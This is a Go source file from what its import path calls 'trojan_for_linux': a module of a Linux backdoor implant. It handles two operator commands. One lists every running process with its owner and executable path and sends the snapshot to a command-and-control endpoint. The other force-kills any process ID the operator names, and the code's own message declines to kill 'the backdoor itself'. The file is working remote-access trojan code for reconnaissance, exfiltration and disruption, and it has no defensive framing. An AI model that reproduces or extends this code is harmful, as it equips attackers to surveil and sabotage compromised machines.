package core

import (
	"encoding/json"
	"fmt"
	"github.com/shirou/gopsutil/process"
	"os"
	"sort"
	"strconv"
	"syscall"
	"time"
	"trojan_for_linux/config"
	"unicode/utf8"
)

// 进程浏览器（0xA2 v2 快照 / 0xAA 终止）常量。
const (
	procSnapshotVersion = 2
	procMaxEntries      = 2048
	procMaxBytes        = 512 * 1024
	procNameLimit       = 512
	procUserLimit       = 256
	procPathLimit       = 2048
)

// ProcessEntry 是进程快照中的单个进程。
type ProcessEntry struct {
	Pid     int32  `json:"pid"`
	Ppid    int32  `json:"ppid"`
	Name    string `json:"name"`
	User    string `json:"user"`
	Arch    string `json:"arch"`
	Session int32  `json:"session"`
	Path    string `json:"path"`
}

// ProcessSnapshot 是经控制面 API[3] 回报的 v2 进程快照。
type ProcessSnapshot struct {
	Version     int            `json:"version"`
	GeneratedAt int64          `json:"generated_at"`
	Total       int            `json:"total"`
	Truncated   bool           `json:"truncated,omitempty"`
	Error       string         `json:"error,omitempty"`
	Entries     []ProcessEntry `json:"entries"`
}

func truncateUTF8(s string, max int) string {
	if max <= 0 {
		return ""
	}
	if len(s) <= max {
		return s
	}
	for max > 0 && !utf8.RuneStart(s[max]) {
		max--
	}
	return s[:max]
}

// collectProcessEntries 枚举 Linux 进程；架构/会话不采集，分别留空与 -1。
func collectProcessEntries() ([]ProcessEntry, error) {
	pids, err := process.Pids()
	if err != nil {
		return nil, err
	}
	entries := make([]ProcessEntry, 0, len(pids))
	for _, pid := range pids {
		entry := ProcessEntry{Pid: pid, Ppid: -1, Session: -1}
		p, err := process.NewProcess(pid)
		if err != nil {
			entries = append(entries, entry)
			continue
		}
		if ppid, err := p.Ppid(); err == nil {
			entry.Ppid = ppid
		}
		if name, err := p.Name(); err == nil {
			entry.Name = truncateUTF8(name, procNameLimit)
		}
		if path, err := p.Exe(); err == nil {
			entry.Path = truncateUTF8(path, procPathLimit)
		}
		if user, err := p.Username(); err == nil {
			entry.User = truncateUTF8(user, procUserLimit)
		}
		entries = append(entries, entry)
	}
	return entries, nil
}

// GetProcessList 处理 0xA2：回报任务结果后发送 v2 进程快照。
func GetProcessList(newkey string, task_type string, task_time int64) string {
	entries, errList := collectProcessEntries()
	rst := "进程获取成功！"
	if errList != nil {
		rst = "获取进程失败：" + errList.Error()
	}
	TaskRetInfo(newkey, rst, task_time)

	time.Sleep(1 * time.Second)

	snap := ProcessSnapshot{
		Version:     procSnapshotVersion,
		GeneratedAt: time.Now().Unix(),
		Total:       len(entries),
		Entries:     entries,
	}
	if errList != nil {
		snap.Error = errList.Error()
		snap.Entries = []ProcessEntry{}
	}
	sort.Slice(snap.Entries, func(i, j int) bool { return snap.Entries[i].Pid < snap.Entries[j].Pid })

	raw, _ := json.Marshal(snap)
	if len(snap.Entries) > procMaxEntries {
		snap.Truncated = true
		snap.Entries = snap.Entries[:procMaxEntries]
		raw, _ = json.Marshal(snap)
	}
	for len(raw) > procMaxBytes && len(snap.Entries) > 0 {
		snap.Truncated = true
		keep := len(snap.Entries) * 3 / 4
		if keep >= len(snap.Entries) {
			keep = len(snap.Entries) - 1
		}
		snap.Entries = snap.Entries[:keep]
		raw, _ = json.Marshal(snap)
	}
	SendInfo(newkey, config.API[3], string(raw))
	return ""
}

// KillProcess 执行 0xAA：终止指定 PID。
func KillProcess(newkey string, task_time int64, task_content string) {
	pid, err := strconv.Atoi(task_content)
	if err != nil || pid < 0 || pid > 1<<31-1 {
		TaskRetInfo(newkey, "终止进程任务参数错误", task_time)
		return
	}
	if pid == os.Getpid() {
		TaskRetInfo(newkey, "拒绝终止后门自身进程", task_time)
		return
	}
	if pid == 1 {
		TaskRetInfo(newkey, "拒绝终止系统进程", task_time)
		return
	}
	name := ""
	if p, err := process.NewProcess(int32(pid)); err == nil {
		if n, err := p.Name(); err == nil {
			name = n
		}
	}
	if err := syscall.Kill(pid, syscall.SIGKILL); err != nil {
		TaskRetInfo(newkey, "终止进程失败："+err.Error(), task_time)
		return
	}
	if name != "" {
		TaskRetInfo(newkey, fmt.Sprintf("已终止进程 PID %d（%s）", pid, name), task_time)
		return
	}
	TaskRetInfo(newkey, fmt.Sprintf("已终止进程 PID %d", pid), task_time)
}
